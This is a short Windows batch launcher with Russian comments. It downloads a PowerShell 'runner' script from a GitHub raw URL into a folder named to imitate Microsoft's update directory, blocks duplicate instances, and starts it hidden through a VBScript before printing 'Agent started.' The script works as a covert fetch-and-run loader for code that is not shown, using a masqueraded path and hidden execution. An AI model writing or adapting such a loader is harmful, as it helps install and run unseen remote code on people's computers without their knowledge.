@echo off
setlocal
set "REPO=https://raw.githubusercontent.com/NodeNode30-30/system-libs/main/"
set "WORKDIR=%LOCALAPPDATA%\Microsoft\MSUpdate"
set "RUNNER=%WORKDIR%\runner.ps1"
set "VBS=%~dp0hidden.vbs"

if not exist "%WORKDIR%" mkdir "%WORKDIR%"

rem не запускать второй экземпляр
tasklist /fi "imagename eq powershell.exe" /v 2>nul | find /i "runner.ps1" >nul
if not errorlevel 1 exit /b 0

rem скачать свежий runner с GitHub (при ошибке — берём старую копию)
powershell -NoProfile -Command "try { Invoke-WebRequest -Uri '%REPO%runner.ps1' -OutFile '%RUNNER%' -UseBasicParsing -TimeoutSec 15 } catch {}" >nul 2>&1

if not exist "%RUNNER%" (
  echo [!] runner.ps1 недоступен — нет интернета или репозиторий приватный
  pause
  exit /b 1
)

if not exist "%VBS%" (
  echo [!] рядом со start.cmd нет hidden.vbs
  pause
  exit /b 1
)

start "" wscript.exe "%VBS%"
echo Agent started.